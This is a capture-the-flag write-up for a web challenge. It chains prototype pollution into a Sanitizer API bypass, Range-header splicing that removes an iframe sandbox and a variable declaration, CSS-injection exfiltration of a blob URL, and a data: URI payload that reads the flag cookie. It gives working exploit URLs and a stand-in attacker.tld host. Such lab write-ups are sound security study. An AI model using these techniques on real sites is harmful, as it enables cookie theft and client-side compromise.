# the-x3-daily

`query-string-parser` is vulnerable to prototype pollution. The only JS logic is inside `index.html`, but no obvious gadgets seem present.

We can set HTML via `#html=...` in the URL and it gets sanitized by the `new Sanitizer("default")` [Sanitizer API](https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API) and the `setHTML()` method. Afterward, the body is walked for elements with an `x-ad` attribute.

If we try to insert a `<div>x`, it's allowed. But `<div x-ad="test">x` it not allowed, removing the element. We don't seem to be able to trigger this attribute with our HTML injection.

## Sanitizer bypass

A [common way](https://securitum.com/prototype-pollution-and-bypassing-client-side-html-sanitizers.html) to bypass client-side sanitizers is with Prototype Pollution, which we have. Would the official Sanitizer API really be vulnerable to it?

The call is:

```js
div.setHTML(html, new Sanitizer("default"));
```

The documentation of [`setHTML()`](https://developer.mozilla.org/en-US/docs/Web/API/Element/setHTML) explains the 2nd argument can have two kinds of values:

> `options`  
> An options object with the following optional parameters:
> > `sanitizer`  
> > A `Sanitizer` or `SanitizerConfig` object which defines what elements of the input will be allowed or removed, or the string "default" for the default configuration...

If we look carefully, it expects an `options` dictionary with a `sanitizer` property, and *inside* there the `Sanitizer` or [`SanitizerConfig`](https://developer.mozilla.org/en-US/docs/Web/API/SanitizerConfig) object. But the code passes `new Sanitizer` directly as the dictionary by mistake. Because that doesn't have the expected `sanitizer` property, it defaults to "default" (very restrictive), doing the same as the developer intended. But this does make the call more fragile.

Because *something* is now passed into the 2nd argument, that something can have prototype properties we are able to pollute. By giving it a `sanitizer` key and object with custom configuration, we can make the sanitizer more relaxed. Just providing any object like `{}` already sets it to the most relaxed setting ("default" is stricter). That allows everything except direct JavaScript execution.

So, a pollution like `__proto__[sanitizer][x]=x` will cause the `setHTML()` to see the 2nd `new Sanitizer` object as a `{sanitizer: {x: "x"}}` object and make the sanitizer much more relaxed.

<http://localhost:8000/#html=%3Cdiv%20x-ad%3D%22test%22%3E&__proto__[sanitizer][x]=x>

The above successfully triggers the `querySelector` code to load `/ads/test.html` in an iframe.

## fetch Range header

In the the function body of the `forEach` loop, a [`fetch()`](https://developer.mozilla.org/en-US/docs/Web/API/Window/fetch) call retrieves the HTML to render as a blob in an iframe later.

```js
const text = await fetch(AD_SERVER.concat("/ads/", id, ".html"), {
  mode: "same-origin"
}).then(r => r.text());
```

The `options` 2nd argument passed here is [also an object that we can pollute](https://portswigger.net/web-security/prototype-pollution/client-side/browser-apis). With `headers` we can set arbitrary request headers for that request. The `id` variable is also user-controlled, allowing path traversal (`../?`) to any path on the `AD_SERVER` host. Can we get arbitrary content to be returned here?

Not immediately. However, we can *change* some of the content that is returned using the [`Range`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Range) header. Nginx supports it for static files and will return half of a response like this:

```js
> await fetch("/", {headers: {Range: "bytes=0-5"}}).then(r => r.text())
< '<!doct'
```

But cutting off some start/end doesn't help in this case, we don't have a reflection on the server-side response. Fortunately, the `Range` header support [*multiple chunks*](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Range#requesting_multiple_ranges) seperated by comma. 

```js
console.log(await fetch("/", {headers: {Range: "bytes=0-5,10-13"}}).then(r => r.text()))
```

```html
--00000000000000000002
Content-Type: text/html; charset=utf-8
Content-Range: bytes 0-5/3874

<!doct
--00000000000000000002
Content-Type: text/html; charset=utf-8
Content-Range: bytes 10-13/3874

html
--00000000000000000002--
```

With this we can choose what parts of the response to include and exclude. Though they are seperated by some multipart boundary garbage. Bits of the response that can be replaced by garbage containing newlines are now targets to be able to skip.

Looking at the code, now it makes sense why practically all lines have `/* ... */` comments above them. These multi-line comments are perfect points for our `Range` header to split at. By providing a range crossing two multi-line comments, the code in between is effectively skipped.

Let's see it in action with this statement near the end of the code:

```js
    iframe.src = blob;
    /* Only allow scripts, not same-origin access */
    iframe.sandbox = "allow-scripts";
    
    /* Replace placeholder in the DOM */
    element.replaceWith(iframe);
```

Our goal will be to skip `iframe.sandbox = "allow-scripts"`. We can do that now by selecting the range from the start to the first `/*` + the range from the last `*/` to the end (`bytes=0-3672,3800-`):

```js
    iframe.src = blob;
    /* 
--00000000000000000003
Content-Type: text/html; charset=utf-8
Content-Range: bytes 3800-3873/3874

*/
    element.replaceWith(iframe);
```

With a prototype pollution, this is now executed in the ad iframe:

<http://localhost:8000/#html=%3Cdiv%20x-ad%3D%22../%3F%22%3E&__proto__[sanitizer][x]=x&__proto__[headers][Range]=bytes%3D0-3672,3800->

But it currently does nothing. `location.hash` within the iframe is `''`, it doesn't inherit it from the top. If we could navigate the blob to a URL with a hash, it can actually execute our chopped-up JavaScript with user input.

## Leaking the Blob URL

[Blob URLs](https://developer.mozilla.org/en-US/docs/Web/URI/Reference/Schemes/blob) are re-usable. If we can get the blob URL that renders inside the iframe, we can navigate to it in another tab with a hash, and it will use our crafted response. Fortunately, it is stored in the `src=` attribute on the same page as we have (sanitized) HTML injection.

That means we can use CSS Injection using a `<style>` tag to leak it character-by-character. Then navigate to it.

There is no CSP, so this a standard case. The [sic](https://github.com/d0nutptr/sic) tool works by chaining hanging CSS imports and exfiltrating by background image. See [s.py](s.py) for my implementation of this.

Now that we have the blob URL on our server, we just navigate to it, right? Unfortunately the browser hits us with an error if we do `location = 'blob:http://localhost:8000/1eb90b81-e62a-485e-a554-e1b6a553e77c`

> Not allowed to load local resource: `blob:http://localhost:8000/1eb90b81-e62a-485e-a554-e1b6a553e77c`

Only the same origin can navigate to it. The initiator is checked. But this is no problem for us any more, because remember we have HTML Injection! Using a [`<meta http-equiv="refresh"`](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/meta#setting_a_page_redirect) tag, we can make the target site redirect to the Blob URL, which is allowed.

<http://localhost:8000/#html=%3Cmeta%20http-equiv%3D%22refresh%22%20content%3D%220%3Bblob:http://localhost:8000/1eb90b81-e62a-485e-a554-e1b6a553e77c%22%3E&__proto__[sanitizer][x]=x>

This redirects the top-level page to `blob:http://localhost:8000/1eb90b81-e62a-485e-a554-e1b6a553e77c`, and by setting the `#` in the `<meta>` URL, we can set its `location.hash` to continue our exploit.

## Undeclaring AD_SERVER

Now that we have user input in our cut-up response, let's make use of it. All we really want is arbitrary content to be returned from the fetch. We already managed to remove the iframe sandbox that would remove `allow-same-origin`, so the content would execute in the context of http://localhost:8000 (blob URLs retain their origin).

It would be great to point the fetched URL to our server, so we can return any HTML that will be rendered.  
Our input `id` is put into `` `${AD_SERVER}/ads/${id}.html` ``. With just path traversal, we can't reach another server. We need to control `AD_SERVER` which is currently set to `location.origin`.

Luckily it's wrapped by multi-line comments again, so we can cut its decalartion out using another `Range`. To then give it a value, we can use our prototype pollution again. Polluting `window` makes undefined variables like `AD_SERVER` resolve from there!

```html
<script>
  /* Configure the ad server */
  const AD_SERVER = location.origin;
  /* Find where to place user content */
  const div = document.querySelector("#reader-content");
```

We cut it up to remove the `const AD_SERVER` line (`bytes=0-2634,2741-3672,3800-`):

```html
<script>
  /* 
--00000000000000000005
Content-Type: text/html; charset=utf-8
Content-Range: bytes 2741-3672/3874

*/
  const div = document.querySelector("#reader-content");
```

Then set `__proto__[AD_SERVER]=https://attacker.tld`. That would execute:

```js
fetch("https://attacker.tld/ad/1.html", {
  mode: "same-origin"
}).then(r => r.text());
```

But we hit another error:

> Request mode is "same-origin" but the URL's origin is not same as the request origin

The `mode: "same-origin"` forces URLs to be same-origin with the initiator, and our `attacker.tld` is certainly not.

Luckily there is another exception: `data:` URIs! These are seen as "same-origin", can be fetched and return arbitrary data. Since we have control over the start of the URL, we can use these.

```js
await fetch("data:text/html,<script>alert(origin)</script>/ad/1.html", {
  mode: "same-origin"
}).then(r => r.text());
// '<script>alert(origin)</script>/ad/1.html'
```

Now we have everything needed to solve the challenge. The flag is in `document.cookie`, which the Blob doesn't immediately have access to. But via a simple `window.open()` on a normal URL we can access it:

```js
w = window.open(location.origin);
setTimeout(() => {
  console.log(w.document.cookie);
}, 1000);
```

See the implementation in [index.html](templates/index.html) for the full client-side exploit.
